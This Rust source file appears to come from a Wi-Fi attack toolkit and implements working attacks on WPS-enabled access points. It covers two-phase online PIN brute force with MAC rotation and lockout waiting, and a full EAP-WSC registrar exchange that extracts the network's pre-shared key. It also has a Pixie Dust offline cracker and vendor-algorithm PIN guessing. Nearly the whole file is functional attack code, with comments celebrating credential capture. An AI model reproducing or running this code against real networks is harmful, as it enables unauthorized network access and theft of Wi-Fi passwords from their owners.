        push_event(shared, events, start, WpsEventKind::BruteForcePhase1Started {
            total: 10000 - start_half1 as u32,
        }, attack_id);

        for h1 in start_half1..10000 {
            if !running.load(Ordering::SeqCst) || attempts >= max_attempts {
                break;
            }

            let pin = wps_pin_from_halves(h1, 0);
            session.reset_for_new_attempt();
            if params.rotate_mac {
                session.our_mac = random_local_mac();
            }
            session.pin = pin.clone();

            {
                let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                i.current_pin = pin.clone();
                i.attempts = attempts;
                i.attempts_half1 = h1 as u32 - start_half1 as u32 + 1;
                i.elapsed = start.elapsed();
            }

            push_event(shared, events, start, WpsEventKind::PinAttempt {
                pin: pin.clone(),
                attempt: attempts,
            }, attack_id);

            let result = wps_single_exchange(
                shared, reader, bssid, ssid, params, session, info, events, running, start, tx_opts, 1,
                ap_capability, ap_rates, attack_id,
            );
            attempts += 1;

            match result {
                ExchangeResult::Half1Correct => {
                    found_half1 = Some(h1);
                    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                    i.half1_found = true;
                    i.half1_pin = format!("{:04}", h1);
                    push_event(shared, events, start, WpsEventKind::Half1Found {
                        half1: format!("{:04}", h1),
                        attempts,
                    }, attack_id);
                    break;
                }
                ExchangeResult::Locked => {
                    let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                    i.lockouts_detected += 1;
                    push_event(shared, events, start, WpsEventKind::LockoutDetected {
                        config_error: 15,
                        delay: params.lockout_delay,
                    }, attack_id);
                    set_phase(shared, info, WpsPhase::LockoutWait, attack_id);
                    // Wait through lockout
                    let wait_end = Instant::now() + params.lockout_delay;
                    while Instant::now() < wait_end && running.load(Ordering::SeqCst) {
                        thread::sleep(Duration::from_secs(1));
                    }
                    push_event(shared, events, start, WpsEventKind::LockoutWaitComplete, attack_id);
                    set_phase(shared, info, WpsPhase::BruteForcePhase1, attack_id);
                }
                ExchangeResult::Stopped => {
                    set_status(info, WpsStatus::Stopped);
                    return;
                }
                _ => {
                    // Wrong PIN or error — continue
                    push_event(shared, events, start, WpsEventKind::PinRejected {
                        pin: pin.clone(),
                        half: 1,
                    }, attack_id);
                }
            }

            // Cleanup + delay between attempts
            send_disassoc(shared, bssid, tx_opts, info, events, start, attack_id);
            if running.load(Ordering::SeqCst) && h1 + 1 < 10000 {
                thread::sleep(params.delay_between_attempts);
            }
        }
    }

    // Check if we found half1
    let half1 = match found_half1 {
        Some(h) => h,
        None => {
            if !running.load(Ordering::SeqCst) {
                set_status(info, WpsStatus::Stopped);
            } else {
                set_status(info, WpsStatus::PinWrong);
            }
            return;
        }
    };

    // ── Phase 2: Find last 3 digits + checksum ──
    set_phase(shared, info, WpsPhase::BruteForcePhase2, attack_id);
    push_event(shared, events, start, WpsEventKind::BruteForcePhase2Started {
        half1: format!("{:04}", half1),
        total: 1000 - start_half2 as u32,
    }, attack_id);

    for h2 in start_half2..1000 {
        if !running.load(Ordering::SeqCst) || attempts >= max_attempts {
            break;
        }

        let pin = wps_pin_from_halves(half1, h2);
        session.reset_for_new_attempt();
        if params.rotate_mac {
            session.our_mac = random_local_mac();
        }
        session.pin = pin.clone();

        {
            let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
            i.current_pin = pin.clone();
            i.attempts = attempts;
            i.attempts_half2 = h2 as u32 - start_half2 as u32 + 1;
            i.elapsed = start.elapsed();
        }

        push_event(shared, events, start, WpsEventKind::PinAttempt {
            pin: pin.clone(),
            attempt: attempts,
        }, attack_id);

        let result = wps_single_exchange(
            shared, reader, bssid, ssid, params, session, info, events, running, start, tx_opts, 2,
            ap_capability, ap_rates, attack_id,
        );
        attempts += 1;

        match result {
            ExchangeResult::PinCorrect { psk } => {
                set_status(info, WpsStatus::Success);
                let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                i.pin_found = Some(pin.clone());
                i.psk_found = Some(psk.clone());
                push_event(shared, events, start, WpsEventKind::PinSuccess { pin, psk }, attack_id);
                return;
            }
            ExchangeResult::Locked => {
                let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                i.lockouts_detected += 1;
                push_event(shared, events, start, WpsEventKind::LockoutDetected {
                    config_error: 15,
                    delay: params.lockout_delay,
                }, attack_id);
                set_phase(shared, info, WpsPhase::LockoutWait, attack_id);
                let wait_end = Instant::now() + params.lockout_delay;
                while Instant::now() < wait_end && running.load(Ordering::SeqCst) {
                    thread::sleep(Duration::from_secs(1));
                }
                push_event(shared, events, start, WpsEventKind::LockoutWaitComplete, attack_id);
                set_phase(shared, info, WpsPhase::BruteForcePhase2, attack_id);
            }
            ExchangeResult::Stopped => {
                set_status(info, WpsStatus::Stopped);
                return;
            }
            _ => {
                push_event(shared, events, start, WpsEventKind::PinRejected {
                    pin: pin.clone(),
                    half: 2,
                }, attack_id);
            }
        }

        send_disassoc(shared, bssid, tx_opts, info, events, start, attack_id);
        if running.load(Ordering::SeqCst) && h2 + 1 < 1000 {
            thread::sleep(params.delay_between_attempts);
        }
    }

    if !running.load(Ordering::SeqCst) {
        set_status(info, WpsStatus::Stopped);
    } else {
        set_status(info, WpsStatus::PinWrong);
    }
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Single WPS EAP-WSC Exchange
// ═══════════════════════════════════════════════════════════════════════════════

/// Result of a single WPS exchange.
#[allow(dead_code)]
enum ExchangeResult {
    /// Got M4 (Pixie Dust data collected). Used by Pixie Dust mode.
    GotM4,
    /// First half correct (got M6). Brute force Phase 1.
    Half1Correct,
    /// PIN fully correct + credentials extracted.
    PinCorrect { psk: String },
    /// PIN wrong — first half rejected.
    Half1Wrong,
    /// PIN wrong — second half rejected.
    Half2Wrong,
    /// AP locked (config error 15 or 18).
    Locked,
    /// Auth failed.
    AuthFailed,
    /// Assoc failed.
    AssocFailed,
    /// EAP exchange failed.
    EapFailed,
    /// M1 not received from AP.
    M1Failed,
    /// M3 not received from AP.
    M3Failed,
    /// Attack stopped.
    Stopped,
}

/// Run one complete WPS exchange as REGISTRAR.
///
/// Flow: Auth → Assoc → EAPOL-Start → EAP Identity → WSC_Start →
///       ← M1 → M2 → ← M3 → M4 → [← M5 → M6 → ← M7 → NACK]
///
/// `depth`: 0 = Pixie Dust (stop at M3, collect E-Hash data)
///          1 = Phase 1 brute force (stop at M5, check first PIN half)
///          2 = Full exchange (through M7, extract PSK)
fn wps_single_exchange(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    params: &WpsParams,
    session: &mut WpsSession,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    start: Instant,
    tx_opts: &TxOptions,
    depth: u8,
    ap_capability: u16,
    ap_rates: &[u8],
    attack_id: AttackId,
) -> ExchangeResult {

    // ── Auth (Open System) ──
    set_phase(shared, info, WpsPhase::Authenticating, attack_id);
    let mut auth_ok = false;
    for attempt in 0..=params.auth_retries {
        if !running.load(Ordering::SeqCst) { return ExchangeResult::Stopped; }
        if attempt > 0 {
            set_detail(info, &format!("AUTH retry {}/{} — waiting {}ms",
                attempt + 1, params.auth_retries + 1, params.auth_retry_delay.as_millis()));
            thread::sleep(params.auth_retry_delay);
        } else {
            set_detail(info, "Sending Open System auth request...");
        }

        let auth_frame = frames::build_auth(
            &session.our_mac,
            &bssid,
            ieee80211::auth_algo::OPEN_SYSTEM,
            1,
            StatusCode::Success,
        );
        tx_frame_repeat(shared, &auth_frame, tx_opts, 3);
        inc_frames_sent(info);
        set_detail_wait(info, &format!("Waiting for auth response (attempt {}/{})",
            attempt + 1, params.auth_retries + 1), params.eap_timeout);

        if let Some(resp) = wait_for_mgmt(reader, &bssid, ieee80211::frame_subtype::AUTH,
                                           params.eap_timeout, running) {
            inc_frames_received(info);
            if let Some((_hdr, body)) = frames::parse_auth(&resp) {
                if body.status == 0 && body.seq == 2 {
                    auth_ok = true;
                    set_detail(info, "Auth response received — authenticated");
                    push_event(shared, events, start, WpsEventKind::AuthSuccess { bssid }, attack_id);
                    break;
                }
            }
        }
    }

    if !auth_ok {
        set_detail(info, &format!("AUTH failed after {} attempts", params.auth_retries + 1));
        push_event(shared, events, start, WpsEventKind::AuthFailed { bssid, attempt: params.auth_retries }, attack_id);
        return ExchangeResult::AuthFailed;
    }

    // ── Assoc with WPS IE ──
    set_phase(shared, info, WpsPhase::Associating, attack_id);
    set_detail(info, "Sending association request with WPS IE...");
    let mut assoc_ok = false;
    let wps_ie = build_wps_assoc_ie();
    for attempt in 0..=params.assoc_retries {
        if !running.load(Ordering::SeqCst) { return ExchangeResult::Stopped; }
        if attempt > 0 {
            set_detail(info, &format!("ASSOC retry {}/{}", attempt + 1, params.assoc_retries + 1));
            thread::sleep(params.auth_retry_delay);
        }

        let mut ies = Vec::with_capacity(256);
        let ssid_bytes = ssid.as_bytes();
        let ssid_len = ssid_bytes.len().min(32) as u8;
        ies.push(0x00); ies.push(ssid_len);
        ies.extend_from_slice(&ssid_bytes[..ssid_len as usize]);

        let basic_rates: Vec<u8> = if ap_rates.is_empty() {
            vec![0x82, 0x84, 0x8B, 0x96, 0x0C, 0x12, 0x18, 0x24]
        } else { ap_rates.iter().take(8).copied().collect() };
        ies.push(0x01); ies.push(basic_rates.len() as u8);
        ies.extend_from_slice(&basic_rates);
        if ap_rates.len() > 8 {
            let ext: Vec<u8> = ap_rates.iter().skip(8).copied().collect();
            ies.push(50); ies.push(ext.len() as u8);
            ies.extend_from_slice(&ext);
        }
        ies.extend_from_slice(&wps_ie);

        let assoc_caps = ap_capability & !0x0010;
        let assoc_frame = frames::build_assoc_request(&session.our_mac, &bssid, assoc_caps, 10, &ies);
        if let Some(frame) = assoc_frame {
            tx_frame_repeat(shared, &frame, tx_opts, 3);
            inc_frames_sent(info);
        }

        set_detail_wait(info, &format!("Waiting for assoc response (attempt {}/{})",
            attempt + 1, params.assoc_retries + 1), params.eap_timeout);
        if let Some(resp) = wait_for_mgmt(reader, &bssid, ieee80211::frame_subtype::ASSOC_RESP,
                                           params.eap_timeout, running) {
            inc_frames_received(info);
            if let Some((_hdr, body)) = frames::parse_assoc_response(&resp) {
                if body.status == 0 {
                    assoc_ok = true;
                    set_detail(info, "Associated with WPS IE");
                    push_event(shared, events, start, WpsEventKind::AssocSuccess { bssid }, attack_id);
                    break;
                }
            }
        }
    }

    if !assoc_ok {
        set_detail(info, &format!("ASSOC failed after {} attempts", params.assoc_retries + 1));
        push_event(shared, events, start, WpsEventKind::AssocFailed { bssid, attempt: params.assoc_retries }, attack_id);
        return ExchangeResult::AssocFailed;
    }

    // ── EAPOL-Start ──
    set_detail(info, "Sending EAPOL-Start...");
    let eapol_start = build_eapol_start_frame(&bssid, &session.our_mac);
    tx_frame_repeat(shared, &eapol_start, tx_opts, 3);
    inc_frames_sent(info);

    // ═══════════════════════════════════════════════════════════════════
    //  EAP Exchange Loop — reaver-style general purpose loop
    //
    //  Handles: Identity Request/Response, WSC_Start, and M1 reception
    //  in a single loop with retransmit handling. The AP may retransmit
    //  Identity Requests before processing our response — we just resend.
    // ═══════════════════════════════════════════════════════════════════

    set_phase(shared, info, WpsPhase::EapIdentity, attack_id);
    set_detail_wait(info, "Waiting for EAP Identity Request", params.eap_timeout);
    let mut id_response_sent = false;
    let mut _wsc_start_received = false;
    let mut m1_received = false;
    let mut eap_deadline = Instant::now() + params.eap_timeout * 3; // overall EAP timeout

    while Instant::now() < eap_deadline && running.load(Ordering::SeqCst) {
        let remaining = eap_deadline.saturating_duration_since(Instant::now());
        let wait_time = remaining.min(params.eap_timeout);

        let eap_data = match wait_for_eap(reader, &bssid, wait_time, running) {
            Some(data) => { inc_frames_received(info); data }
            None => {
                // Timeout — retry EAPOL-Start before identity, identity response after it,
                // while the overall EAP deadline still allows a reply.
                if !id_response_sent {
                    let eapol_start = build_eapol_start_frame(&bssid, &session.our_mac);
                    let _ = shared.tx_frame(&eapol_start, tx_opts);
                    inc_frames_sent(info);
                    continue;
                }
                if Instant::now() < eap_deadline {
                    let identity_resp = build_eap_identity_response(session.eap_id);
                    let data_frame = build_data_frame(&bssid, &session.our_mac, &identity_resp);
                    tx_frame_repeat(shared, &data_frame, tx_opts, 3);
                    inc_frames_sent(info);
                    continue;
                }
                break;
            }
        };

        if eap_data.len() < 2 { continue; }
        session.eap_id = eap_data[1];

        // Check EAP code byte
        let eap_code = eap_data[0];

        // EAP-Failure (code 4)
        if eap_code == 4 {
            push_event(shared, events, start, WpsEventKind::EapFailure, attack_id);
            return ExchangeResult::Locked;
        }

        // Try parsing as EAP-WSC (Expanded type 254)
        if let Some(wsc) = parse_eap_wsc(&eap_data) {
            match wsc.op_code {
                opcode::WSC_START => {
                    // AP sent WSC_Start — it's ready for the exchange
                    _wsc_start_received = true;
                    set_phase(shared, info, WpsPhase::WscStart, attack_id);
                    set_detail(info, "WSC_Start received — waiting for M1...");
                    push_event(shared, events, start, WpsEventKind::WscStartReceived, attack_id);
                    eap_deadline = Instant::now() + params.eap_timeout * 3;
                    continue; // now wait for M1
                }
                opcode::WSC_MSG => {
                    // This should be M1 from the AP
                    set_phase(shared, info, WpsPhase::M1Received, attack_id);
                    set_detail(info, "M1 received — parsing AP device info + public key...");
                    // Dump M1 TLVs for protocol debugging
                    {
                        use std::io::Write;
                        if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true)
                            .open("/tmp/wifikit_wps_eap_debug.txt") {
                            let _ = writeln!(f, "\n=== M1 BODY DUMP ({} bytes) ===", wsc.body.len());
                            for tlv in WpsTlvIterator::new(wsc.body) {
                                let val_hex: String = tlv.data.iter().take(32).map(|b| format!("{:02x}", b)).collect::<Vec<_>>().join(" ");
                                let truncated = if tlv.data.len() > 32 { "..." } else { "" };
                                let _ = writeln!(f, "  TLV {:04x} len={}: {}{}", tlv.attr_type, tlv.data.len(), val_hex, truncated);
                            }
                            let _ = writeln!(f, "=== END M1 DUMP ===\n");
                        }
                    }
                    if !session.parse_m1(wsc.body) { return ExchangeResult::M1Failed; }
                    push_event(shared, events, start, WpsEventKind::MessageReceived { msg_type: WpsMessageType::M1 }, attack_id);

                    // Emit AP device info
                    let di = &session.ap_device_info;
                    push_event(shared, events, start, WpsEventKind::ApDeviceInfo {
                        manufacturer: di.manufacturer.clone(),
                        model_name: di.model_name.clone(),
                        model_number: di.model_number.clone(),
                        serial_number: di.serial_number.clone(),
                        device_name: di.device_name.clone(),
                    }, attack_id);
                    {
                        let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                        i.ap_manufacturer = di.manufacturer.clone();
                        i.ap_model_name = di.model_name.clone();
                        i.ap_model_number = di.model_number.clone();
                        i.ap_serial_number = di.serial_number.clone();
                        i.ap_device_name = di.device_name.clone();
                    }
                    m1_received = true;
                    break;
                }
                opcode::WSC_NACK => {
                    if let Some(ce) = extract_config_error(wsc.body) {
                        push_event(shared, events, start, WpsEventKind::WscNackReceived { config_error: Some(ce) }, attack_id);
                        if ce == 15 || ce == 18 { return ExchangeResult::Locked; }
                    }
                    return ExchangeResult::M1Failed;
                }
                _ => continue, // unknown opcode, keep looping
            }
        }

        // Not EAP-WSC — likely an EAP Identity Request (type 1)
        // Check if it's an Identity Request and (re)send our response
        if eap_data.len() >= 5 && eap_code == 1 {
            // EAP-Request, check type byte at offset 4
            let eap_type = eap_data[4];
            if eap_type == 1 {
                // Identity Request — (re)send Identity Response
                let identity_resp = build_eap_identity_response(session.eap_id);
                let data_frame = build_data_frame(&bssid, &session.our_mac, &identity_resp);

                // Debug: dump the exact frame we're sending
                {
                    use std::io::Write;
                    if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true)
                        .open("/tmp/wifikit_wps_eap_debug.txt") {
                        let hex: String = data_frame.iter().take(80).map(|b| format!("{:02x}", b)).collect::<Vec<_>>().join(" ");
                        let _ = writeln!(f, "\n>>> TX IDENTITY RESPONSE ({} bytes) eap_id={} our_mac={}",
                            data_frame.len(), session.eap_id, session.our_mac);
                        let _ = writeln!(f, ">>> TX HEX: {}", hex);
                    }
                }

                tx_frame_repeat(shared, &data_frame, tx_opts, 3);
                inc_frames_sent(info);
                if !id_response_sent {
                    set_detail(info, "Sending EAP Identity: WFA-SimpleConfig-Registrar-1-0");
                    push_event(shared, events, start, WpsEventKind::EapIdentitySent, attack_id);
                    id_response_sent = true;
                    set_phase(shared, info, WpsPhase::WscStart, attack_id);
                }
                continue; // keep looping for WSC_Start/M1
            }
        }

        // Unknown EAP frame — skip and keep looping
    }

    if !m1_received {
        if !id_response_sent {
            return ExchangeResult::EapFailed;
        }
        return ExchangeResult::M1Failed;
    }

    // ── Send M2 (registrar nonce, PKr) ──
    set_phase(shared, info, WpsPhase::M2Sent, attack_id);
    set_detail(info, "Deriving AuthKey + KeyWrapKey from DH exchange...");

    // Derive keys: DH shared secret from PKe + our privkey
    let enrollee_mac = session.ap_device_info.mac_address.unwrap_or(*bssid.as_bytes());
    session.derive_keys(&enrollee_mac);
    if !session.has_keys { return ExchangeResult::M1Failed; }
    push_event(shared, events, start, WpsEventKind::KeysDerived, attack_id);
    set_detail(info, "Keys derived — building M2 with registrar nonce + PKr...");

    let m2_body = match session.build_m2_body(params) {
        Some(b) => b,
        None => return ExchangeResult::EapFailed,
    };
    // Debug: dump M2 TLV body for protocol analysis
    {
        use std::io::Write;
        if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true)
            .open("/tmp/wifikit_wps_eap_debug.txt") {
            let _ = writeln!(f, "\n=== M2 BODY DUMP ({} bytes) ===", m2_body.len());
            for tlv in WpsTlvIterator::new(&m2_body) {
                let val_hex: String = tlv.data.iter().take(32).map(|b| format!("{:02x}", b)).collect::<Vec<_>>().join(" ");
                let truncated = if tlv.data.len() > 32 { "..." } else { "" };
                let _ = writeln!(f, "  TLV {:04x} len={}: {}{}", tlv.attr_type, tlv.data.len(), val_hex, truncated);
            }
            let _ = writeln!(f, "=== END M2 DUMP ===\n");
        }
    }
    session.last_msg_body = m2_body.clone();
    let m2_eap = build_eap_wsc_msg(session.eap_id, opcode::WSC_MSG, &m2_body);
    let m2_frame = build_data_frame(&bssid, &session.our_mac, &m2_eap);
    tx_frame_repeat(shared, &m2_frame, tx_opts, 3);
    let tx_res = shared.tx_frame(&m2_frame, tx_opts);
    {
        use std::io::Write;
        if let Ok(mut f) = std::fs::OpenOptions::new().create(true).append(true).open("/tmp/wps_crypto_debug.txt") {
            let hexs = |b: &[u8]| b.iter().map(|x| format!("{:02x}", x)).collect::<String>();
            let _ = writeln!(f, "M1BODY={}\nM2BODY={}\nM2FRAME={}\nM2TX={:?}", hexs(&session.last_msg_body), hexs(&m2_body), hexs(&m2_frame), tx_res);
        }
    }
    inc_frames_sent(info);
    push_event(shared, events, start, WpsEventKind::MessageSent { msg_type: WpsMessageType::M2 }, attack_id);
    set_detail_wait(info, "M2 sent \u{2014} waiting for M3 (E-Hash1, E-Hash2)", params.eap_timeout);

    // ── Receive M3 from AP (E-Hash1, E-Hash2) ──
    // Skip duplicate/retransmitted M1 frames while waiting for M3 or NACK.
    reader.drain();
    set_phase(shared, info, WpsPhase::M3Received, attack_id);
    let m3_deadline = Instant::now() + params.eap_timeout * 2;
    loop {
        let remaining = m3_deadline.saturating_duration_since(Instant::now());
        if remaining.is_zero() || !running.load(Ordering::SeqCst) {
            return ExchangeResult::M3Failed;
        }
        let eap_data = match wait_for_eap(reader, &bssid, remaining, running) {
            Some(data) => { inc_frames_received(info); data }
            None => return ExchangeResult::M3Failed,
        };
        if eap_data.first() == Some(&4) { return ExchangeResult::Locked; }
        let Some(wsc) = parse_eap_wsc(&eap_data) else { continue; };
        if wsc.op_code == opcode::WSC_NACK {
            let ce = extract_config_error(wsc.body);
            eprintln!("[wps] M3 NACK config_error={:?}", ce);
            if let Some(ce) = ce {
                push_event(shared, events, start, WpsEventKind::WscNackReceived { config_error: Some(ce) }, attack_id);
                if ce == 15 || ce == 18 { return ExchangeResult::Locked; }
            }
            return ExchangeResult::M3Failed;
        }
        if wsc.op_code != opcode::WSC_MSG { continue; }
        if let Some(msg) = parse_wps_message(wsc.body) {
            if msg.msg_type == WpsMessageType::M1 {
                // AP retransmits M1 while waiting for a valid M2 (common when TX frames are lossy).
                // Resend M2 on every retransmitted M1 so the AP eventually receives it.
                tx_frame_repeat(shared, &m2_frame, tx_opts, 3);
                inc_frames_sent(info);
                continue;
            }
        }
        session.eap_id = eap_data[1];
        if !session.parse_m3(wsc.body) {
            let head: String = wsc.body.iter().take(24).map(|b| format!("{:02x}", b)).collect();
            eprintln!("[wps] parse_m3 failed len={} head={}", wsc.body.len(), head);
            continue;
        }
        push_event(shared, events, start, WpsEventKind::MessageReceived { msg_type: WpsMessageType::M3 }, attack_id);
        break;
    }

    // For Pixie Dust, we stop here — we have E-Hash1/E-Hash2 for offline cracking
    if depth == 0 {
        return ExchangeResult::GotM4; // Pixie Dust: got E-Hash data
    }

    // ── Send M4 (R-Hash1, R-Hash2, encrypted R-S1) ──
    set_phase(shared, info, WpsPhase::M4Sent, attack_id);
    set_detail(info, "M3 parsed — building M4 with R-Hash1, R-Hash2...");
    let m4_body = match session.build_m4_body() {
        Some(b) => b,
        None => return ExchangeResult::EapFailed,
    };
    session.last_msg_body = m4_body.clone();
    let m4_eap = build_eap_wsc_msg(session.eap_id, opcode::WSC_MSG, &m4_body);
    let m4_frame = build_data_frame(&bssid, &session.our_mac, &m4_eap);
    tx_frame_repeat(shared, &m4_frame, tx_opts, 3);
    inc_frames_sent(info);
    push_event(shared, events, start, WpsEventKind::MessageSent { msg_type: WpsMessageType::M4 }, attack_id);
    set_detail_wait(info, "M4 sent \u{2014} waiting for M5 (validates first PIN half)", params.eap_timeout);

    // ── Receive M5 from AP (encrypted E-S1 — first half correct!) ──
    // If NACK here: first PIN half is WRONG
    reader.drain();
    set_phase(shared, info, WpsPhase::M5Received, attack_id);
    let eap_data = match wait_for_eap(reader, &bssid, params.eap_timeout, running) {
        Some(data) => { inc_frames_received(info); data }
        None => return ExchangeResult::Half1Wrong,
    };

    if let Some(wsc) = parse_eap_wsc(&eap_data) {
        if wsc.op_code == opcode::WSC_NACK || eap_data.first() == Some(&4) {
            if let Some(ce) = extract_config_error(wsc.body) {
                if ce == 15 || ce == 18 { return ExchangeResult::Locked; }
            }
            return ExchangeResult::Half1Wrong;
        }
        if wsc.op_code != opcode::WSC_MSG { return ExchangeResult::Half1Wrong; }
        session.eap_id = eap_data[1];

        if !session.parse_m5(wsc.body) { return ExchangeResult::Half1Wrong; }
        push_event(shared, events, start, WpsEventKind::MessageReceived { msg_type: WpsMessageType::M5 }, attack_id);
    } else {
        return ExchangeResult::Half1Wrong;
    }

    // First half correct! For brute force Phase 1, return here.
    if depth == 1 {
        return ExchangeResult::Half1Correct;
    }

    // ── Send M6 (encrypted R-S2) ──
    set_phase(shared, info, WpsPhase::M6Sent, attack_id);
    let m6_body = match session.build_m6_body() {
        Some(b) => b,
        None => return ExchangeResult::EapFailed,
    };
    session.last_msg_body = m6_body.clone();
    let m6_eap = build_eap_wsc_msg(session.eap_id, opcode::WSC_MSG, &m6_body);
    let m6_frame = build_data_frame(&bssid, &session.our_mac, &m6_eap);
    let _ = shared.tx_frame(&m6_frame, tx_opts);
    inc_frames_sent(info);
    push_event(shared, events, start, WpsEventKind::MessageSent { msg_type: WpsMessageType::M6 }, attack_id);

    // ── Receive M7 from AP (encrypted E-S2 + credentials!) ──
    // If NACK here: second PIN half is WRONG
    reader.drain();
    set_phase(shared, info, WpsPhase::M7Received, attack_id);
    let eap_data = match wait_for_eap(reader, &bssid, params.eap_timeout, running) {
        Some(data) => { inc_frames_received(info); data }
        None => return ExchangeResult::Half2Wrong,
    };

    if let Some(wsc) = parse_eap_wsc(&eap_data) {
        if wsc.op_code == opcode::WSC_NACK || eap_data.first() == Some(&4) {
            return ExchangeResult::Half2Wrong;
        }
        if wsc.op_code != opcode::WSC_MSG { return ExchangeResult::Half2Wrong; }
        session.eap_id = eap_data[1];

        // Parse M7 — extract credentials (the holy grail!)
        if let Some(psk) = session.parse_m7(wsc.body) {
            push_event(shared, events, start, WpsEventKind::MessageReceived { msg_type: WpsMessageType::M7 }, attack_id);

            // Send WSC_NACK to cleanly terminate (we have what we need)
            let nack_body = build_wsc_nack(&session.e_nonce, &session.r_nonce, config_error::NO_ERROR);
            let nack_eap = build_eap_wsc_msg(session.eap_id, opcode::WSC_NACK, &nack_body);
            let nack_frame = build_data_frame(&bssid, &session.our_mac, &nack_eap);
            let _ = shared.tx_frame(&nack_frame, tx_opts);
            inc_frames_sent(info);

            return ExchangeResult::PinCorrect { psk };
        } else {
            return ExchangeResult::Half2Wrong;
        }
    }

    ExchangeResult::Half2Wrong
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Pixie Dust Offline Cracker
// ═══════════════════════════════════════════════════════════════════════════════

/// Try to crack WPS PIN offline using known weak E-S1/E-S2 patterns (Pixie Dust).
///
/// As Registrar, we have E-Hash1/E-Hash2 from AP's M3.
/// E-Hash1 = HMAC(AuthKey, E-S1 || PSK1[0:16] || PKe || PKr)
/// If E-S1 is predictable (zero, nonce-derived, etc.), brute force PIN halves.
fn pixie_crack(session: &WpsSession) -> Option<String> {
    let zero16 = [0u8; 16];

    // E-S1 candidates: actual (if we got M5), zero, enrollee nonce
    let mut es1_candidates: Vec<&[u8; 16]> = vec![&zero16];
    if session.has_e_s1 {
        es1_candidates.insert(0, &session.e_s1);
    }
    // Also try enrollee nonce as E-S1 (some weak implementations do this)
    es1_candidates.push(&session.e_nonce);

    let mut es2_candidates: Vec<&[u8; 16]> = vec![&zero16];
    if session.has_e_s2 {
        es2_candidates.insert(0, &session.e_s2);
    }
    es2_candidates.push(&session.e_nonce);

    for es1 in &es1_candidates {
        for pin1 in 0u16..10000 {
            let half1_str = format!("{:04}", pin1);

            let psk1 = match wps_hmac_sha256(&session.authkey, half1_str.as_bytes()) {
                Some(h) => h,
                None => continue,
            };

            // E-Hash1 = HMAC(AuthKey, E-S1 || PSK1[0:16] || PKe || PKr)
            let computed = match wps_hmac_sha256_multi(
                &session.authkey,
                &[*es1, &psk1[..16], &session.pke, &session.pubkey],
            ) {
                Some(h) => h,
                None => continue,
            };

            if computed == session.e_hash1 {
                // First half found! Crack second half.
                for es2 in &es2_candidates {
                    for pin2_3 in 0u16..1000 {
                        let full7 = pin1 as u32 * 1000 + pin2_3 as u32;
                        let chk = wps_pin_checksum(full7);
                        let half2_str = format!("{:03}{}", pin2_3, chk);

                        let psk2 = match wps_hmac_sha256(&session.authkey, half2_str.as_bytes()) {
                            Some(h) => h,
                            None => continue,
                        };
                        // E-Hash2 = HMAC(AuthKey, E-S2 || PSK2[0:16] || PKe || PKr)
                        let computed2 = match wps_hmac_sha256_multi(
                            &session.authkey,
                            &[*es2, &psk2[..16], &session.pke, &session.pubkey],
                        ) {
                            Some(h) => h,
                            None => continue,
                        };

                        if computed2 == session.e_hash2 {
                            return Some(format!("{}{}", half1_str, half2_str));
                        }
                    }
                }
            }
        }
    }

    None
}

// ═══════════════════════════════════════════════════════════════════════════════
//  Computed PIN — try vendor-specific PIN generation algorithms
// ═══════════════════════════════════════════════════════════════════════════════

#[allow(clippy::too_many_arguments)]
fn run_computed_pins(
    shared: &SharedAdapter,
    reader: &crate::pipeline::PipelineSubscriber,
    bssid: MacAddress,
    ssid: &str,
    params: &WpsParams,
    session: &mut WpsSession,
    info: &Arc<Mutex<WpsInfo>>,
    events: &Arc<EventRing<WpsEvent>>,
    running: &Arc<AtomicBool>,
    start: Instant,
    tx_opts: &TxOptions,
    ap_capability: u16,
    ap_rates: &[u8],
    serial: &Option<String>,
    attack_id: AttackId,
) {
    use crate::protocol::wps_pin_gen::generate_pins;

    let candidates = generate_pins(&bssid, serial.as_deref());
    if candidates.is_empty() {
        push_event(shared, events, start, WpsEventKind::PinGenFailed, attack_id);
        return;
    }

    push_event(shared, events, start, WpsEventKind::PinGenStarted { candidates: candidates.len() }, attack_id);

    for (idx, candidate) in candidates.iter().enumerate() {
        if !running.load(Ordering::SeqCst) { break; }

        push_event(shared, events, start, WpsEventKind::PinGenAttempt {
            pin: candidate.pin.clone(),
            algo: candidate.algo.name().to_string(),
            attempt: idx + 1,
            total: candidates.len(),
        }, attack_id);

        // Set the PIN for this exchange
        session.pin = candidate.pin.clone();

        // Update info
        {
            let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
            i.current_pin = candidate.pin.clone();
            i.attempts += 1;
        }

        // Try full exchange (depth=2: complete through M7, extract credentials)
        let result = wps_single_exchange(
            shared, reader, bssid, ssid, params, session, info, events, running, start,
            tx_opts, 2, ap_capability, ap_rates, attack_id,
        );

        match result {
            ExchangeResult::PinCorrect { psk } => {
                push_event(shared, events, start, WpsEventKind::PinGenSuccess {
                    pin: candidate.pin.clone(),
                    algo: candidate.algo.name().to_string(),
                    psk: psk.clone(),
                }, attack_id);
                set_status(info, WpsStatus::Success);
                let mut i = info.lock().unwrap_or_else(|e| e.into_inner());
                i.pin_found = Some(candidate.pin.clone());
                i.psk_found = Some(psk);
                return;
            }
            ExchangeResult::Locked => {
                set_status(info, WpsStatus::Locked);
                return;
            }
            _ => {
                // PIN wrong or exchange failed — try next candidate
                if params.delay_between_attempts > Duration::ZERO {
                    thread::sleep(params.delay_between_attempts);
                }
            }
        }
    }

    push_event(shared, events, start, WpsEventKind::PinGenFailed, attack_id);
}

/// Enhanced Pixie Dust cracking: try simple candidates first, then PRNG recovery modes.
///
/// Order:
/// 1. Simple mode (zero, e_nonce, actual E-S1 if available) — instant
/// 2. Ralink LFSR recovery from E-Nonce — instant if LFSR state reconstructs
/// 3. eCos simple LCG — ~33M candidates, seconds
/// 4. Realtek timestamp — ~172K candidates, fast
